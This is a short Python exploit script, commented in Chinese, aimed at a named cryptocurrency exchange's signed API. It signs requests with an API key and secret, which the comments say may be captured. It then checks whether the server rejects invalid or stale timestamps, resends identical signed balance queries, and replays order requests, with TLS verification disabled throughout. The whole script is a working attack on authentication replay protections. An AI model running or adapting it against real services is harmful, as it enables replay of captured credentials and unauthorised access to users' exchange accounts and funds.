import hmac,hashlib,json,time,requests
# 用法：填入任一条已捕获（或自建）的已签名请求的 key/secret/path/body
K='<api_key>'; SEC='<secret>'
OPEN='https://openapi.fameex.com'
def req(method,path,body=None,ts=None):
    body_s=json.dumps(body,separators=(',',':')) if body is not None else None
    ts=str(ts if ts is not None else int(time.time()*1000))
    p=ts+method.upper()+path+(body_s or '')
    sg=hmac.new(SEC.encode(),p.encode(),hashlib.sha256).hexdigest()
    h={'X-CH-APIKEY':K,'X-CH-TS':ts,'X-CH-SIGN':sg,'Content-Type':'application/json'}
    r=requests.request(method,OPEN+path,headers=h,data=body_s,timeout=25,verify=False)
    print(ts,r.status_code,r.text[:200]); return r
# 1) 时间戳不校验
for t in ['0','abc','-1',int(time.time()*1000)-2592000000,int(time.time()*1000)+2592000000]:
    req('GET','/sapi/v1/account/balance?symbols=USDT',ts=t)
# 2) 无 nonce：同一 ts+sign 连发
fixed=int(time.time()*1000)-2592000000
for i in range(5):
    req('GET','/sapi/v1/account/balance?symbols=USDT',ts=fixed)
# 3) 交易类重放（order/test 无副作用；order 需余额）
body={'symbol':'BTCUSDT','side':'BUY','type':'LIMIT','volume':'0.0001','price':'10000'}
for i in range(3):
    req('POST','/sapi/v1/order/test',body=body,ts=fixed)